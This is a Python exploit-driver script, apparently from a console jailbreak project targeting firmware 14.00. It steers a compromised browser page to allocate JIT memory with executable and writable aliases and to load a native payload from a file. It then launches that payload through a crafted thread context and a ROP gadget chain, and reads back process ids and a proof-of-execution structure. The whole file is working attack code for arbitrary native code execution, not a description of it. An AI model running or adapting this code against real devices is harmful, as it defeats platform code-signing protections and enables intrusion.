# -*- coding: utf-8 -*-
# fd12.py — 2026-12-18 23:25: NATIVE CODE ON THE PAGE — the prior art's path (firmware 14.00, tried here as a black box).
#   jit:      jitshm_create(0, 0x4000, 7) → execFd; jitshm_alias(execFd, 3) → writeFd; an executable mapping (prot 5, shared) and a
#             writable one of the same memory (prot 3, shared)
#   load F:   the bytes of file F into the writable mapping through the page's pipe (at most 0x800 a piece), read back and compared
#   call E:   a child thread whose context starts AT E with rdi = the structure of the prior art's proof payload (13 qwords); its stack is a
#             short chain that stores the return value into a cell and leaves by thr_exit; the structure is read back afterwards
#   ids:      uid, euid, gid, egid
#   Rules kept: every pipe write at most 0x800 bytes; no read_memory from JavaScript; MAP_FIXED never; every syscall number was read
#   from the project's own table (sysent-names-13.60.csv) before this page named it.
import ast, json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
sys.path.insert(0, '/tmp/v19/work')
import fdlib as L
import kwalk

ast.parse(open(__file__, encoding='utf8').read())
say = L.say
STATE = '/tmp/v19/work/fd12-state.json'
JIT_CREATE, JIT_ALIAS, MMAP, THR_CREATE, THR_EXIT = 533, 534, 477, 430, 431
GETPID, GETUID, GETEUID, GETGID, GETEGID = 20, 24, 25, 47, 43
SHARED, SIZE = 1, 0x4000


def load():
    return json.load(open(STATE)) if os.path.exists(STATE) else {}


def save(st):
    json.dump(st, open(STATE, 'w'), indent=1)


def call_context(arg, entry, start):
    """the register frame of a child thread as fdlib builds it for a parked thread (fdlib.thread_context), with rip = ENTRY,
    rsp = START and rdi = ARG"""
    c = bytearray(0x500)
    for off, val in ((0x48, arg), (0x50, 0), (0x58, 0), (0x60, 0), (0x68, 0), (0x70, 0), (0x78, 0), (0xc0, 0x43), (0xe0, entry),
                     (0xf0, 0x202), (0xf8, start), (0x100, 0x3b), (0x108, 0x480), (0x110, 0x10000)):
        struct.pack_into('<Q', c, off, val)
    return bytes(c)


def call_chain(cell, start, g):
    """the thread's stack: when the called code returns, rdi becomes the cell, the return value is stored there, then thr_exit"""
    chain = [g['pop_rdi'], cell, g['store'], g['pop_rdi'], 0, g['pop_rax'], THR_EXIT, g['wrap'], g['pop_rsp'], start + 8 * 8]
    return b''.join(struct.pack('<Q', x) for x in chain)


def hb(magic, out, wrap, limit=1000):
    """the structure of the prior art's proof payload: magic, out, magic_out, syscall wrapper, notify_fn, req, expected_pid,
    pid_ret, notify_ret, limit, sum, expected_sum"""
    return struct.pack('<13Q', magic, out, 0, wrap, 0, 0, 0, 0, 0, limit, 0, limit * (limit + 1) // 2, 0)


def main():
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    st = load()
    say('fd12.py %s %s %s' % (time.strftime('%H:%M:%S'), step, ' '.join(sys.argv[2:])))
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s, run %s; module %s; %s polls, %s commands' % (ping.get('tag'), ping.get('run'), ping.get('module'), ping.get('polls'), ping.get('done')))
    if ping.get('run') != st.get('run'):
        st = {'run': ping.get('run')}
        save(st)
    g = L.gadgets()

    if step == 'ids':
        r, _ = L.call([(GETUID, [], None), (GETEUID, [], None), (GETGID, [], None), (GETEGID, [], None)], 'getuid geteuid getgid getegid')
        say('uid %s euid %s gid %s egid %s' % tuple(r))
    elif step == 'jit':
        r, _ = L.call([(JIT_CREATE, [0, SIZE, 7], 'e')], 'jitshm_create(0, 0x4000, 7)', 40.0)
        if r[0] == 'E':
            say('jitshm_create is refused on this page as it is (errno %s)' % r[0])
            return
        st['exec'] = r[0]
        r, _ = L.call([(JIT_ALIAS, [st['exec'], 3], 'e')], 'jitshm_alias(%d, 3)' % st['exec'], 40.0)
        if r[0] == 'E':
            say('jitshm_alias is refused (errno %s)' % r[0])
            return
        st['write'] = r[0]
        r, _ = L.call([(MMAP, [0, SIZE, 5, SHARED, st['exec'], 0], 'e'), (MMAP, [0, SIZE, 3, SHARED, st['write'], 0], 'e')], 'mmap executable and writable', 40.0)
        say('jitshm: executable fd %d, writable fd %d; mappings %s' % (st['exec'], st['write'], r))
        if r[0] == 'E' or r[1] == 'E':
            raise SystemExit('a mapping of the jit memory was refused')
        st['rx'], st['rw'] = r[0], r[1]
        save(st)
    elif step == 'load':
        path = sys.argv[2] if len(sys.argv) > 2 else '/tmp/v19/work/payloadbuild/out/probe.bin'
        data = open(path, 'rb').read()
        assert 0 < len(data) <= SIZE
        L.write_mem(st['rw'], data, 'the payload into the writable mapping (%d bytes)' % len(data))
        back = L.pieces(st['rw'], len(data))
        st['payload'] = dict(file=os.path.basename(path), size=len(data), sha=__import__('hashlib').sha256(data).hexdigest()[:16])
        save(st)
        if back != data:
            raise SystemExit('the bytes read back from the writable mapping are not the payload')
        say('the payload is in the executable memory: %d bytes at %#x (read back alike); entry = %#x + its offset' % (len(data), st['rx'], st['rx']))
    elif step == 'call':
        entry = int(sys.argv[2], 0)
        pid = L.call([(GETPID, [], None)], 'getpid')[0][0]
        R = int(kwalk.real_send(dict(c=[], mm=[0x8000]), 'the room of the call', 40.0)['ma'], 16)
        CTX, TID, HB, OUT, CELL, START = R, R + 0x800, R + 0x1000, R + 0x1100, R + 0x1200, R + 0x4f08   # the stack starts 8 mod 16, as after a call (SSE code relies on it)
        assert START % 16 == 8
        MAGIC = 0x1337cafebeef0001
        h = bytearray(hb(MAGIC, OUT, g['wrap']))
        struct.pack_into('<Q', h, 0x30, pid)                                   # expected_pid
        L.write_mem(HB, bytes(h), 'the structure of the proof')
        L.write_mem(CTX, call_context(HB, entry, START), 'the context of the calling thread')
        L.write_mem(START, call_chain(CELL, START, g), 'the stack of the calling thread')
        assert L.pieces(CTX, 0x118) == call_context(HB, entry, START)[:0x118]
        r, _ = L.call([(THR_CREATE, [CTX, TID, 0, 0, 0, 0], 'e')], 'thr_create: call %#x' % entry, 40.0)
        say('thr_create → %s' % r[0])
        if r[0] == 'E':
            return
        L.js('await sleep(500);\nreturn 1;', 'half a second for the thread', 20.0)
        cell = struct.unpack('<Q', L.pieces(CELL, 8))[0]
        back = struct.unpack('<13Q', L.pieces(HB, 0x68))
        say('the return value in the cell: %#x%s' % (cell, '  ("HOME" — every check of the payload held)' if cell == 0x484f4d45 else ''))
        say('the structure as the thread left it: magic_out %#x (the magic is %#x), pid_ret %d (getpid said %d), notify_ret %d, sum %d (expected %d)' % (
            back[2], MAGIC, back[7], pid, back[8], back[10], back[11]))
        say('*out: %#x' % struct.unpack('<Q', L.pieces(OUT, 8))[0])
        st['call'] = dict(entry=entry, ret=cell, magic_out=back[2], pid_ret=back[7], sum=back[10])
        save(st)
    else:
        say('steps: ids | jit | load FILE | call ENTRY')
        say('state: %s' % json.dumps(st)[:400])
    L.alive(step or 'ping')


if __name__ == '__main__':
    main()
